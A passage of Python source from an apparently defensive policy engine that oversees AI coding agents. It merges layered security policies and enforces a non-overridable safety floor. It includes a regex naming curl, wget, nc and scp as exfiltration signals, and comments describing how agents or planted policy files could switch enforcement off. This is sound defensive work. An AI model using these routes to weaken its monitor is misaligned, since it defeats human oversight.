_PLAIN_ARGS = r"(?:[ \t]+[^\s;&|`$()<>]+)"
_PRISMOR_STATUS_CMD = re.compile(
    r"^\s*(?:[^\s;&|`$()<>]*/)?(?:prismor|immunity-agent)"
    rf"(?:\s+(?:scope|status|doctor|version|help)\b{_PLAIN_ARGS}*"
    r"|\s+cloak\s+(?:list|(?:[a-z]+\s+)?(?:--help|-h))|\s+query\s+--schema"
    r"|\s+(?:--?(?:version|help)|-h))?" + _SAFE_TAIL
)
# Commands joined by `;`, `&&` or `||` are exempt only when every one of them is.
_CHAIN_SEP = re.compile(r";|&&|\|\|")


_PRE_EVENTS = {"pretooluse", "beforeshellexecution", "beforemcpexecution"}
_POST_EVENTS = {"posttooluse", "aftershellexecution", "aftermcpexecution"}


def _call_key(event: Dict[str, Any]) -> Tuple[Any, ...]:
    raw = (event.get("metadata") or {}).get("raw") or {}
    call_id = raw.get("tool_use_id") or raw.get("toolUseId") or raw.get("call_id") if isinstance(raw, dict) else None
    if call_id:
        return ("id", str(call_id))
    return ("call", event.get("type"), event.get("command"), event.get("path"), event.get("url"))


def _hook_event(event: Dict[str, Any]) -> str:
    """The hook event name, lower-cased. Live events carry ``agent_event``; a
    session read back from the store carries ``agentEvent`` (`prismor analyze`
    on a saved session counted every Pre/Post pair twice)."""
    return str(event.get("agent_event") or event.get("agentEvent") or "").lower()


def pre_twin_index(events: List[Dict[str, Any]], index: int) -> Optional[int]:
    """Index of the pre-action event of the same tool call as the post-action
    ``events[index]``, or None. A post event repeats the call's command/path, so
    every rule that matched the call fires on it again: one tool call, two
    findings (field test: each detect-only shell finding stored twice)."""
    event = events[index]
    if _hook_event(event) not in _POST_EVENTS:
        return None
    key = _call_key(event)
    for j in range(index - 1, max(-1, index - 50), -1):
        prev = events[j]
        if _hook_event(prev) in _PRE_EVENTS and _call_key(prev) == key:
            return j
    return None


def drop_post_twin_findings(findings: List[Dict[str, Any]], events: List[Dict[str, Any]],
                            index: int, prior: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """``findings`` for ``events[index]`` minus rules its pre twin already raised."""
    twin = pre_twin_index(events, index) if 0 <= index < len(events) else None
    if twin is None:
        return findings
    seen = {f.get("ruleId") for f in prior if f.get("eventIndex") == twin}
    return [f for f in findings if f.get("ruleId") not in seen]


def _is_prismor_status_output(event: Dict[str, Any]) -> bool:
    if str(event.get("agent_event") or "") != "PostToolUse" or event.get("type") != "shell":
        return False
    cmd = str(event.get("command") or "").strip()
    if "\n" in cmd or "\r" in cmd:  # `\s` in the regex would let a newline start a second command
        return False
    parts = [p for p in _CHAIN_SEP.split(cmd) if p.strip()]
    return bool(parts) and all(_PRISMOR_STATUS_CMD.match(p) for p in parts)

# The agent's own auto-memory: notes it wrote about this project (#915).
# Descriptive text about secrets ("`.env` reads are blocked", "the scrubber
# replaces vault values") keyword-scores as credential exfiltration.
_AGENT_MEMORY_PATH = re.compile(r"/\.claude/projects/[^/]+/memory/[^/]+$|/\.codex/memories/[^/]+$")
_PLAIN_READ_CMD = re.compile(rf"^\s*(?:cat|head|tail|less|bat|sed\s+-n\s+\S+)\b({_PLAIN_ARGS}+)\s*$")
# `| head` / `| grep x` only trims the same issue text, so it keeps the cap (#882).
_GH_VIEW_CMD = re.compile(rf"^\s*gh\s+(?:issue|pr)\s+view\b{_PLAIN_ARGS}*" + _SAFE_TAIL)
# Something the text could actually send data TO. Issue and PR bodies about
# the guard quote attack phrases; without a target they are not an attack.
_EXFIL_TARGET = re.compile(
    r"\b(?:send|post|upload|forward|transmit|exfiltrat\w*|to)\b[^\n]{0,60}https?://"
    r"|\b(?:curl|wget|nc|ncat|scp)\s|\b\d{1,3}(?:\.\d{1,3}){3}\b",
    re.IGNORECASE,
)


def _reads_agent_memory(event: Dict[str, Any]) -> bool:
    """A completed read whose every file is in the agent's own memory dir."""
    if str(event.get("agent_event") or "") != "PostToolUse":
        return False
    if event.get("type") == "file_read":
        paths = [str(event.get("path") or "")]
    elif event.get("type") == "shell":
        m = _PLAIN_READ_CMD.match(str(event.get("command") or ""))
        paths = [w for w in (m.group(1).split() if m else []) if not w.startswith("-")]
    else:
        return False
    return bool(paths) and all(
        _AGENT_MEMORY_PATH.search(os.path.expanduser(p).replace("\\", "/")) for p in paths)


def _is_gh_view_output(event: Dict[str, Any]) -> bool:
    return (str(event.get("agent_event") or "") == "PostToolUse"
            and event.get("type") == "shell"
            and _GH_VIEW_CMD.match(str(event.get("command") or "")) is not None)


class PolicyEngine:
    """Loads, merges, and evaluates YAML-based security policies."""

    def __init__(
        self,
        workspace: Optional[Path] = None,
        policy_path: Optional[Path] = None,
    ) -> None:
        self.workspace: Optional[Path] = workspace
        self.rules: List[CompiledRule] = []
        # Blocking rules of the nearest parent policy (see _parent_rules).
        # Apart from ``rules``, whose ids are unique.
        self.parent_rules: List[CompiledRule] = []
        self.allowlists: List[AllowlistEntry] = []
        # Rule ids the signed org policy sets. Local layers can't loosen them.
        self._org_rule_ids: set[str] = set()
        self._pre_local: Dict[str, Dict[str, Any]] = {}
        # Every rule after all layers merged, switched-off ones included.
        self.merged_rules: Dict[str, Dict[str, Any]] = {}
        self.block_categories: set[str] = set()
        self._manifest_re: Optional[re.Pattern[str]] = None
        self.egress_allowlist = []
        self.egress: EgressPolicy = EgressPolicy()
        self.data_boundary: DataBoundaryPolicy = DataBoundaryPolicy()
        self._data_boundary_source: str = "default"
        self._agent_connections_source: str = "default"
        # Off until _load reads settings.agent_connections; set here so an early
        # return from _load still leaves evaluate() something to read.
        from prismor.runtime.agent_connections import ConnectionPolicy
        self.agent_connections = ConnectionPolicy()
        # Which policy layer last set the egress config. "remote" means the org
        # signed it, which is what makes an enforce verdict authoritative.
        self._egress_source: str = "default"
        self._pii_source: str = "default"
        # Which policy layer set settings.default_mode (see decision_layer).
        self._default_mode_source: str = "default"
        # Set when the workspace's .prismor/policy.yaml could not be parsed. The
        # broken layer is skipped (built-in + org policy still apply) rather
        # than raised: an exception here used to crash hook-dispatch with exit 1,
        # which agents treat as "allow" - one typo switched enforcement off.
        self.project_policy_error: Optional[str] = None
        # True when project_policy_error is set and the last valid copy of the
        # file is enforced in its place (see _load_last_good).
        self.project_policy_fallback: bool = False
        self.rate_limit: Optional[Dict[str, int]] = None
        # settings.models / settings.spend_budgets (see budgets.py); an
        # invalid value is dropped and reported through spend_error.
        self.models: Optional[Dict[str, Any]] = None
        self.spend_budgets: Optional[List[Dict[str, Any]]] = None
        self.spend_error: Optional[str] = None
        # settings.mcp_servers (see mcp_allowlist.py); same handling.
        self.mcp_servers: Optional[Dict[str, Any]] = None
        self.mcp_servers_error: Optional[str] = None
        #: Rules a repo's policy may neither change nor allowlist.
        self._project_locked_rule_ids: set[str] = set()
        self.mcp_tool_repeat_limits: Dict[str, Dict[str, int]] = {}
        self.mcp_tool_repeat_limits_error: Optional[str] = None
        self.mcp_tool_repeat_limits_source = "default"
        self.mcp_session_tool_limit: Optional[int] = None
        self.mcp_session_tool_limit_error: Optional[str] = None
        self.mcp_session_tool_limit_source = "default"
        self.rate_limit_source: str = "default"
        self.rate_limit_error: Optional[str] = None
        self.denial_breaker: Optional[Dict[str, Any]] = None
        self.denial_breaker_source: str = "default"
        self.denial_breaker_error: Optional[str] = None
        self.outputs: List[Dict[str, Any]] = []
        self.semantic_guard_config: Dict[str, Any] = {}
        # settings.injection_gating (opt-in): empty = off. See _gate_after_injection.
        self.injection_gating: Dict[str, Any] = {}
        self.sandbox_config: Dict[str, Any] = {}
        self.agent_notices: bool = False
        # Off until settings.pii.enabled. The object exists so a caller can
        # read it before _load finishes; evaluate() does not scan while disabled.
        self.pii: PiiSettings = PiiSettings()
        self._semantic_guard = None  # lazy-instantiated on first uncertain event
        # Optional caller-supplied taint store, used instead of the per-session
        # file. Set by stateless callers that reconstruct taint by replay
        # (see InMemoryTaintStore); None keeps the normal on-disk behaviour.
        self.taint_override: Optional[Any] = None
        self.remote_policy_meta: Dict[str, Any] = {}
        self._default_mode_explicit: bool = False
        self.pack_errors: List[str] = []
        self.packs_loaded: List[str] = []
        # True when this policy names its blocking set rule by rule
        # (settings.selection: explicit, written by `prismor setup`) and that
        # choice is locally authoritative. See _resolve_mode.
        self.explicit_selection: bool = False
        self._load(workspace, policy_path)
        if workspace is not None and policy_path is None:
            try:
                self.parent_rules = self._parent_rules(workspace)
            except Exception as exc:  # it can only add blocks: go on without it
                sys.stderr.write(f"[prismor] parent policy not applied: {exc}\n")

    @property
    def estimates_spend(self) -> bool:
        return bool(self.spend_budgets and self.merged_rules.get("spend-budget-projected", {}).get("enabled"))

    def _parent_rules(self, workspace: Path) -> List[CompiledRule]:
        """Blocking rules from the nearest parent policy, for a folder that has
        neither a policy nor a .git of its own.

        The CLI treats such a folder as part of the parent (see
        ``infer_default_workspace``); a global hook treats it as its own
        workspace. Reading the parent's file as this folder's policy would let
        one planted in a shared parent switch rules off, so only rules that
        block there are taken, next to this folder's own rules and never in
        place of them. The parent's exceptions apply to the parent's rules only.
        ponytail: rules only; settings (egress, sandbox, ...) and an old-style
        parent policy that blocks through ``block_categories`` are not taken."""
        from prismor.runtime.store import infer_default_workspace
        parent = infer_default_workspace(workspace)
        if parent == workspace.resolve() or not _own_policy_file(parent):
            return []
        theirs = PolicyEngine(workspace=parent)

        def raw(engine: "PolicyEngine", rule_id: str) -> Dict[str, Any]:
            return {k: v for k, v in (engine.merged_rules.get(rule_id) or {}).items() if k[:1] != "_"}

        mine = {r.id: r for r in self.rules}
        out: List[CompiledRule] = []
        for rule in theirs.rules:
            # `modify` rewrites the command, which is more than a block.
            if rule.action == "modify" or theirs._resolve_mode(rule) != "enforce":
                continue
            own = mine.get(rule.id)
            if (own is not None and self._resolve_mode(own) == "enforce"
                    and raw(self, rule.id) == raw(theirs, rule.id)):
                continue
            rule.owner = theirs
            out.append(rule)
        return out

    @property
    def is_legacy_policy(self) -> bool:
        """True for a policy that predates per-rule observe/enforce: it sets
        ``block_categories`` but never opts into the new model (no
        ``settings.default_mode``/``mode`` and no rule-level ``mode``).

        Such a policy keeps its original semantics through the enforce bridge in
        ``cli.py`` — its ``block_categories`` still block when installed with
        ``--mode enforce`` — so upgrading an existing install doesn't silently
        stop blocking. Any policy that adopts the per-rule model (sets a mode
        anywhere) is fully policy-authoritative and ignores this bridge.
        """
        return (
            bool(self.block_categories)
            and not self._default_mode_explicit
            and not any(r.mode for r in self.rules)
        )

    def _resolve_mode(self, rule: "CompiledRule") -> str:
        """Effective observe/enforce for a finding raised by ``rule``.

        Per-rule mode, else the policy's ``default_mode``; ``should_block()``
        blocks only on "enforce". Two exceptions sit above that:

        * **Self-protection** (``_SELF_PROTECTION_RULE_IDS``) always enforces.
          Nothing in a policy file can leave the agent free to rewrite Prismor's
          own wiring; only a password-verified unlock window lifts it, and that
          is applied at dispatch, not here.
        * **The safety floor** (core rule ids / core block categories) enforces
          regardless of ``default_mode`` — unless this policy declared
          ``settings.selection: explicit``, i.e. the operator chose their
          blocking set rule by rule in `prismor setup` and did not choose this
          one. That opt-in is honored only for a locally-authored policy on an
          unmanaged workspace (see ``self.explicit_selection``), so it can never
          downgrade an org-managed install.

        The floor only applies to rules whose action is "block"; a rule that
        explicitly declares action: "warn" is honored as a warning even inside a
        core category — otherwise a warn-intended rule silently hard-blocks.
        """
        return self.explain_mode(rule)[0]

    def explain_mode(self, rule: "CompiledRule") -> Tuple[str, str]:
        """``(mode, why)`` -- the same decision as :meth:`_resolve_mode`, plus
        the reason in words.

        Kept as the single source of truth precisely because the answer is not
        obvious: a rule can carry ``action: block`` and still only warn, and
        working out which of five levers decided that meant reading this file,
        ``hooks.should_block`` and the policy YAML together.
        """
        if rule.owner is not None and rule.owner is not self:
            return rule.owner.explain_mode(rule)
        if rule.id in _SELF_PROTECTION_RULE_IDS:
            return "enforce", "self-protection rule — always enforces"
        if (
            rule.action == "block"
            and (rule.id in _NON_OVERRIDABLE_RULE_IDS or rule.category in _CORE_BLOCK_CATEGORIES)
            and not self.explicit_selection
        ):
            why = ("safety floor: non-overridable rule id"
                   if rule.id in _NON_OVERRIDABLE_RULE_IDS
                   else f"safety floor: core block category {rule.category!r}")
            return "enforce", why
        floor_waived = (
            rule.action == "block"
            and (rule.id in _NON_OVERRIDABLE_RULE_IDS or rule.category in _CORE_BLOCK_CATEGORIES)
            and self.explicit_selection
        )
        note = " (floor waived: settings.selection is explicit)" if floor_waived else ""
        if rule.when_invalid:
            return "observe", "when: does not parse — reports only until it is fixed"
        if rule.action == "instruct":
            # Ahead of device mode: an enforce override must not turn advice
            # into a block (an unknown action on an enforce finding blocks).
            return "observe", "action: instruct — allows the call and sends guidance; never blocks"
        if self.device_mode:
            return self.device_mode, f"device mode override{note}"
        if rule.mode:
            return rule.mode, f"rule sets mode: {rule.mode}{note}"
        if rule.warn_only:
            # An admin who wrote "warn" meant report, not block: an enforcing
            # default_mode must not turn their rule into a hard block. Setting
            # mode: enforce on the rule itself still does.
            return "observe", "action: warn — reports only (set mode: enforce on the rule to block)"
        return self.default_mode, f"policy default_mode: {self.default_mode}{note}"

    def decision_layer(self, rule: "CompiledRule") -> str:
        """Which policy layer decided ``rule``'s observe/enforce, following the
        same branches as :meth:`explain_mode`: builtin (self-protection or the
        safety floor), device (console device override), or the layer that set
        the rule's own mode / the policy default_mode -- local (~/.prismor),
        project, org (signed remote) or repo_exemption."""
        if rule.owner is not None and rule.owner is not self:
            return rule.owner.decision_layer(rule)
        mode, why = self.explain_mode(rule)
        if why.startswith(("self-protection", "safety floor")):
            return "builtin"
        if why.startswith("device mode"):
            return "device"
        src = rule.mode_layer if rule.mode else self._default_mode_source
        return _LAYER_NAMES.get(src, src)

    def _match_exemption(self, workspace: Optional[Path], settings: Dict[str, Any]) -> Optional[Dict[str, Any]]:
        """Find an admin-granted, non-expired exemption matching this workspace's
        repo, from the signed bundle's ``settings.repo_exemptions``. Returns the
        exemption dict (with id/reason/overlay) or None."""
        if workspace is None:
            return None
        exemptions = settings.get("repo_exemptions")
        if not isinstance(exemptions, list) or not exemptions:
            return None
        try:
            from prismor.runtime.enterprise import workspace_scope as _scope
            remote = _scope.detect_git_remote(workspace)
        except Exception:
            remote = None
        if not remote:
            return None
        now_iso = _now_iso_z()
        for ex in exemptions:
            if not isinstance(ex, dict):
                continue
            pattern = str(ex.get("pattern", ""))
            expires = ex.get("expires")
            if expires and str(expires) < now_iso:
                continue  # expired — server should also drop it, but be safe
            try:
                from prismor.runtime.enterprise import workspace_scope as _scope
                if pattern and _scope._matches(remote, pattern):
                    return ex
            except Exception:
                continue
        return None

    def _apply_override(
        self,
        override_raw: Dict[str, Any],
        rules_by_id: Dict[str, Dict[str, Any]],
        allowlist_raw: List[Dict[str, Any]],
        settings: Dict[str, Any],
        source: str,
    ) -> None:
        """Merge one override layer (project or remote) into the working policy.

        Honors ``_NON_OVERRIDABLE_RULE_IDS`` for every layer: no override —
        local project *or* signed remote — may disable or weaken a core rule.
        Overrides may strengthen them (e.g. add patterns) and may freely add or
        replace non-core rules. Settings are merged key-by-key, so a later layer
        wins (remote is applied after project = org-admin authoritative).
        """
        _layer_settings = override_raw.get("settings") or {}
        if "mcp_tool_repeat_limits" in _layer_settings:
            from prismor.runtime.ratelimit import validate_repeat_limits
            errors = validate_repeat_limits(_layer_settings["mcp_tool_repeat_limits"])
            if errors:
                self.mcp_tool_repeat_limits_error = "; ".join(errors)
                return
        if "mcp_session_tool_limit" in _layer_settings:
            from prismor.runtime.ratelimit import validate_session_tool_limit
            errors = validate_session_tool_limit(_layer_settings["mcp_session_tool_limit"])
            if errors:
                self.mcp_session_tool_limit_error = "; ".join(errors)
                return
        if "rate_limit" in _layer_settings:
            from prismor.runtime.ratelimit import validate_settings
            _rate_errors = validate_settings(_layer_settings["rate_limit"])
            if _rate_errors:
                # Reject the whole invalid layer before it can weaken the
                # previous rate rules while leaving their settings behind.
                self.rate_limit_error = "; ".join(_rate_errors)
                return
        if "denial_breaker" in _layer_settings:
            from prismor.runtime.ratelimit import validate_denial_breaker
            _db_errors = validate_denial_breaker(_layer_settings["denial_breaker"])
            if _db_errors:
                # Reject the whole invalid layer before it can weaken earlier layers.
                self.denial_breaker_error = "; ".join(_db_errors)
                return
        # A repo may bring its own MCP allow list, but not replace or switch off
        # the one the user or the machine's admin already set.
        if source == "project" and settings.get("mcp_servers") is not None:
            self._project_locked_rule_ids.add("mcp-server-not-allowed")
        # The org layer comes last, so undo what the local layers already did.
        if source == "remote" and _layer_settings.get("mcp_servers") is not None:
            _rid = "mcp-server-not-allowed"
            self._org_rule_ids.add(_rid)
            if (rules_by_id.get(_rid) or {}).get("_layer") in _LOCAL_LAYERS:
                rules_by_id[_rid] = self._drop_local_loosening(rules_by_id[_rid], {"id": _rid})
            if isinstance(settings.get("rule_exemptions"), list):
                settings["rule_exemptions"] = _without_exemptions(settings["rule_exemptions"], {_rid})
        for rule in override_raw.get("rules", []) or []:
            rule_id = rule.get("id", "")
            if source == "project" and rule_id in self._project_locked_rule_ids:
                sys.stderr.write(f"[prismor] Ignoring the project policy's change to '{rule_id}' "
                                 "(settings.mcp_servers is set in an earlier policy layer)\n")
                continue
            default = rules_by_id.get(rule_id)
            # A rule is floor-protected if its own id is hand-listed OR its
            # default category is one of the core block categories — matching
            # by category too closes the gap where a rule's category was added
            # to _CORE_BLOCK_CATEGORIES (protecting its finding `mode`) without
            # also adding its id to _NON_OVERRIDABLE_RULE_IDS (protecting
            # `enabled`/`patterns`/`action`), which let an override fully
            # disable "remote-execution" outright — see PrismorSec/prismor#140.
            _is_floor = is_floor_protected_rule(rule_id, default)
            if _is_floor:
                if not rule.get("enabled", True):
                    sys.stderr.write(
                        f"[prismor] Ignoring {source} override for non-overridable "
                        f"rule '{rule_id}' (cannot be disabled)\n"
                    )
                    continue
                if default:
                    merged = {**default, **rule}
                    merged["enabled"] = True  # force enabled
                    # Category is part of floor membership: changing it would
                    # enable narrowing conditions and weakening by later layers.
                    # event_types/fields set what the rule sees: narrowing them
                    # (e.g. event_types: [ui_action]) would let it never match.
                    for _k in ("category", "event_types", "fields"):
                        if _k in default:
                            merged[_k] = default[_k]
                        else:
                            merged.pop(_k, None)
                    # Core protections are ADD-ONLY: their default patterns,
                    # action, and severity can never be replaced or weakened,
                    # only extended. Without restoring action/severity here, an
                    # override could leave the rule "enabled" with its original
                    # patterns but set action=allow/severity=LOW — should_block()
                    # is protected via the separate mode clamp below, but
                    # anything that reads the finding's action directly (e.g.
                    # `prismor check`'s exit code) would not be — see #141.
                    merged["patterns"] = default["patterns"]  # block full-replace neuter
                    merged["action"] = default["action"]
                    merged["severity"] = default["severity"]
                    if merged.pop("disable_patterns", None) is not None:
                        sys.stderr.write(
                            f"[prismor] Ignoring disable_patterns on core rule '{rule_id}' (cannot be weakened)\n"
                        )
                    # Union add_patterns across layers (strengthen-only), so a later
                    # layer can't silently drop an earlier layer's custom detections.
                    _adds = list(dict.fromkeys([*(default.get("add_patterns") or []), *(rule.get("add_patterns") or [])]))
                    if _adds:
                        merged["add_patterns"] = _adds
                    merged["_layer"] = source
                    if "mode" in rule:
                        merged["_mode_layer"] = source
                    rules_by_id[rule_id] = merged
                    continue
            # Field-level merge so a sparse overlay (e.g. just {id, mode: enforce})
            # flips one field without dropping the rule's patterns/category. A full
            # overlay rule still fully overrides — every key it provides wins.
            existing = rules_by_id.get(rule["id"])
            if source == "remote":
                self._org_rule_ids.add(rule["id"])
                if isinstance(existing, dict) and existing.get("_layer") in _LOCAL_LAYERS:
                    existing = self._drop_local_loosening(existing, rule)
            if isinstance(existing, dict):
                merged = {**existing, **rule}
                # add_patterns/disable_patterns are UNIONED across layers (project
                # < remote < exemption), not last-writer-wins — otherwise a later
                # layer would silently wipe an earlier layer's custom patterns.
                for _k in ("add_patterns", "disable_patterns"):
                    _u = list(dict.fromkeys([*(existing.get(_k) or []), *(rule.get(_k) or [])]))
                    if _u:
                        merged[_k] = _u
                merged["_layer"] = source
                if "mode" in rule:
                    merged["_mode_layer"] = source
                if "enabled" in rule:
                    merged["_enabled_layer"] = source
                rules_by_id[rule["id"]] = merged
            else:
                # No existing rule with this id. Treat it as a brand-new rule only
                # if it's a complete definition; a sparse entry (e.g. just
                # {id, mode: enforce}) that names a rule which doesn't exist is a
                # typo/no-op — ignore it with a warning rather than crash the
                # compile on missing required fields (fail-open hazard).
                _required = ("severity", "category", "title", "event_types")
                _missing = [k for k in _required if k not in rule]
                if _missing:
                    sys.stderr.write(
                        f"[prismor] Ignoring {source} override for unknown rule "
                        f"'{rule.get('id', '')}' (no such rule to override; not a "
                        f"complete new rule — missing {', '.join(_missing)})\n"
                    )
                    continue
                rule["_layer"] = source
                if "mode" in rule:
                    rule["_mode_layer"] = source
                if "enabled" in rule:
                    rule["_enabled_layer"] = source
                rules_by_id[rule["id"]] = rule
        allowlist_raw.extend(
            {**a, "_source": source} if isinstance(a, dict) else a
            for a in override_raw.get("allowlists", []) or [])
        override_settings = dict(override_raw.get("settings", {}) or {})
        # sandbox.outer: trust drops Prismor's confinement, so a repo may not set
        # it, and a repo's own sandbox block must not erase the user's value.
        # ponytail: with workspace == ~ the user file loads as "project", so the
        # key is ignored there (fails closed).
        if source == "project" and isinstance(override_settings.get("sandbox"), dict):
            block = dict(override_settings["sandbox"])
            if block.pop("outer", None) is not None:
                sys.stderr.write(
                    "[prismor] Ignoring settings.sandbox.outer from the project policy layer "
                    "(set it in ~/.prismor/policy.yaml)\n")
            earlier = settings.get("sandbox")
            if isinstance(earlier, dict) and "outer" in earlier:
                block["outer"] = earlier["outer"]
            override_settings["sandbox"] = block
        # `selection: explicit` makes the safety floor opt-in, so it is a
        # local-only affordance for a developer's own machine. Arriving from the
        # signed org bundle (or a repo exemption overlay) it would mean an admin
        # had turned the floor off fleet-wide, which the floor exists to prevent.
        if source not in ("project", "user", "system") and "selection" in override_settings:
            sys.stderr.write(
                f"[prismor] Ignoring settings.selection from the {source} policy layer "
                f"(the safety floor stays on for managed workspaces)\n"
            )
            override_settings.pop("selection", None)
        # device_mode is the console's per-device kill switch. A repo or local
        # file may tighten it to enforce, never set observe: that would downgrade
        # every non-floor rule from a file any agent in the repo can write.
        if (source != "remote"
                and str(override_settings.get("device_mode", "")).lower() == "observe"):
            sys.stderr.write(
                f"[prismor] Ignoring settings.device_mode: observe from the {source} policy layer "
                "(only the console may set a device to observe)\n"
            )
            override_settings.pop("device_mode", None)
        if source == "project" and isinstance(override_settings.get("rule_exemptions"), list):
            override_settings["rule_exemptions"] = _without_exemptions(
                override_settings["rule_exemptions"], self._project_locked_rule_ids)
        # Admin-granted, from the signed bundle. A repo must not exempt itself.
        if source != "remote" and "repo_exemptions" in override_settings:
            sys.stderr.write(f"[prismor] Ignoring settings.repo_exemptions from the {source} policy layer "
                             "(only the signed org policy may set it)\n")
            override_settings.pop("repo_exemptions")
        if "mcp_servers" in override_settings and source == "project" and self._project_locked_rule_ids:
            sys.stderr.write("[prismor] Ignoring settings.mcp_servers from the project policy layer "
                             "(already set in an earlier policy layer)\n")
            override_settings.pop("mcp_servers")
        # Identity config names the issuer whose tokens Prismor believes. From a
        # repo or local file it would let whoever writes that file mint users
        # and roles, so only the signed org policy may set it.
        if source != "remote" and "identity" in override_settings:
            sys.stderr.write(
                f"[prismor] Ignoring settings.identity from the {source} policy layer "
                f"(only the signed org policy or eval-server flags may set it)\n"
            )
            override_settings.pop("identity", None)
        # Same reasoning for Copilot Studio: its tenant / app allowlist decides
        # whose Entra tokens the eval-server accepts. Console or env only.
        if source != "remote" and "copilot_studio" in override_settings:
            sys.stderr.write(
                f"[prismor] Ignoring settings.copilot_studio from the {source} policy layer "
                f"(only the signed org policy or PRISMOR_COPILOT_STUDIO_* env may set it)\n"
            )
            override_settings.pop("copilot_studio", None)
        if "block_categories" in override_settings:
            cats = set(override_settings.get("block_categories") or [])
            dropped = _CORE_BLOCK_CATEGORIES - cats
            if dropped:
                sys.stderr.write(
                    f"[prismor] {source} override dropped core block categories "
                    f"{sorted(dropped)} — restoring (cannot be weakened)\n"
                )
                override_settings["block_categories"] = sorted(cats | _CORE_BLOCK_CATEGORIES)
        # Record which layer owns the egress config. The remote (org-signed)
        # layer is applied last, so if it sets egress it wins here too — and
        # that provenance is what lets an org enforce verdict survive a local
        # observe downgrade (see EgressPolicy.evaluate / runtime.py).
        if "egress" in override_settings or "egress_allowlist" in override_settings:
            self._egress_source = source
        if "data_boundary" in override_settings:
            self._data_boundary_source = source
        if "agent_connections" in override_settings:
            self._agent_connections_source = source
        if "mcp_tool_repeat_limits" in override_settings:
            self.mcp_tool_repeat_limits_source = source
            self.mcp_tool_repeat_limits_error = None
        if "mcp_session_tool_limit" in override_settings:
            self.mcp_session_tool_limit_source = source
            self.mcp_session_tool_limit_error = None
        if "rate_limit" in override_settings:
            self.rate_limit_source = source
            self.rate_limit_error = None
        if isinstance(override_settings.get("denial_breaker"), dict):
            from prismor.runtime.ratelimit import DENIAL_BREAKER_DEFAULTS
            _db_in = override_settings["denial_breaker"]
            _db_earlier = settings.get("denial_breaker")
            if source == "remote":
                # Signed org policy resets over defaults — never inherit looser
                # local/project thresholds (e.g. consecutive: 999).
                override_settings["denial_breaker"] = {
                    **DENIAL_BREAKER_DEFAULTS,
                    **_db_in,
                }
                self.denial_breaker_source = "remote"
                self.denial_breaker_error = None
            elif source == "project" and isinstance(_db_earlier, dict) and _db_earlier.get("enabled") is True:
                # Project layer is tighten-only when user/system already enabled the breaker.
                _db_merged = {**DENIAL_BREAKER_DEFAULTS, **_db_earlier}
                if _db_in.get("enabled") is False:
                    sys.stderr.write(
                        "[prismor] Ignoring settings.denial_breaker.enabled: false from the "
                        "project policy layer (already enabled in an earlier policy layer)\n"
                    )
                _db_merged["enabled"] = True
                if "consecutive" in _db_in:
                    _db_merged["consecutive"] = min(int(_db_merged["consecutive"]), int(_db_in["consecutive"]))
                if "total" in _db_in:
                    _db_merged["total"] = min(int(_db_merged["total"]), int(_db_in["total"]))
                if "action" in _db_in:
                    if _db_merged["action"] != "block" and _db_in["action"] == "block":
                        _db_merged["action"] = "block"
                override_settings["denial_breaker"] = _db_merged
                self.denial_breaker_error = None
            else:
                override_settings["denial_breaker"] = {
                    **DENIAL_BREAKER_DEFAULTS,
                    **(_db_earlier if isinstance(_db_earlier, dict) else {}),
                    **_db_in,
                }
                self.denial_breaker_source = source
                self.denial_breaker_error = None
        if "default_mode" in override_settings or "mode" in override_settings:
            self._default_mode_source = source
        # semantic_guard is a nested stanza with its own defaults (enabled,
        # thresholds, fields). A layer that only sets `provider`/`model` must
        # not replace the whole dict, or the guard silently turns off.
        if isinstance(override_settings.get("semantic_guard"), dict):
            override_settings["semantic_guard"] = {
                **(settings.get("semantic_guard") or {}),
                **override_settings["semantic_guard"],
            }
        # Same shape as semantic_guard: a project that sets `enabled: true`
        # keeps the default entity list, threshold and model.
        if isinstance(override_settings.get("pii"), dict):
            # The org's stanza lands on the shipped defaults, not on the local
            # one: a laptop's `allow_list` or `entities: []` would otherwise
            # survive wherever the org left that key out.
            base = PiiSettings().as_dict() if source == "remote" else (settings.get("pii") or {})
            override_settings["pii"] = {**base, **override_settings["pii"]}
            # An exemption is the org's own signed relaxation, still its stanza.
            self._pii_source = "remote" if source == "exemption" else source
        # The boundary ships on. A block that leaves `enabled` out (only `mode:
        # enforce`, or the `trusted_domains` a block message suggests) changes
        # what it names and keeps the rest; replacing the whole stanza turned
        # the boundary off. A block that sets `enabled` stands on its own:
        # merging would put the shipped per_domain allowances back into it.
        # The org's lands on the shipped defaults, as for pii.
        if "data_boundary" in override_settings:
            block = override_settings["data_boundary"]
            if block is None or (isinstance(block, dict) and block.get("enabled") is None):
                base = self._shipped_data_boundary if source == "remote" else settings.get("data_boundary")
                override_settings["data_boundary"] = {
                    **(base or {}), **{k: v for k, v in (block or {}).items() if k != "enabled"}}
        # Named conditions merge per name: an org layer redefining `is_finance`
        # wins over the project's, but does not erase the project's other names
        # (which its own rules still reference).
        if isinstance(override_settings.get("conditions"), dict) and isinstance(settings.get("conditions"), dict):
            override_settings["conditions"] = {**settings["conditions"], **override_settings["conditions"]}
        settings.update(override_settings)

    def _apply_packs(self, rules_by_id: Dict[str, Dict[str, Any]]) -> None:
        try:
            from prismor.runtime import policy_packs
            packs, self.pack_errors = policy_packs.load_all()
        except Exception as exc:  # a broken pack store must never break enforcement
            self.pack_errors = [f"policy packs could not be loaded: {exc}"]
            return
        for name, raw in packs:
            if name not in self.packs_loaded:
                self.packs_loaded.append(name)
            for rule in raw.get("rules") or []:
                existing = rules_by_id.get(str(rule.get("id", ""))) if isinstance(rule, dict) else None
                problem = pack_rule_problem(rule, existing)
                if problem:
                    msg = f"policy pack '{name}': {problem} (ignored)"
                    self.pack_errors.append(msg)
                    sys.stderr.write(f"[prismor] {msg}\n")
                    continue
                if existing is None:
                    rules_by_id[rule["id"]] = {**rule, "_layer": "pack", "_pack": name,
                                               **({"_mode_layer": "pack"} if "mode" in rule else {})}
                    continue
                merged = dict(existing)
                if "mode" in rule:
                    merged["mode"], merged["_mode_layer"] = "enforce", "pack"
                if "severity" in rule:
                    merged["severity"] = str(rule["severity"]).upper()
                adds = list(dict.fromkeys([*(existing.get("add_patterns") or []),
                                           *(rule.get("add_patterns") or [])]))
                if adds:
                    merged["add_patterns"] = adds
                rules_by_id[rule["id"]] = merged

    def _drop_local_loosening(self, local: Dict[str, Any], org: Dict[str, Any]) -> Dict[str, Any]:
        """The rule as the org layer should see it: what it was before any local
        layer touched it, plus only the local changes that tighten it.

        A field-level merge would otherwise keep every key the org entry leaves
        out, so a local ``enabled: false``, ``disable_patterns`` or narrower
        ``patterns`` would survive on a rule the org enforces.
        """
        base = self._pre_local.get(local.get("id", ""))
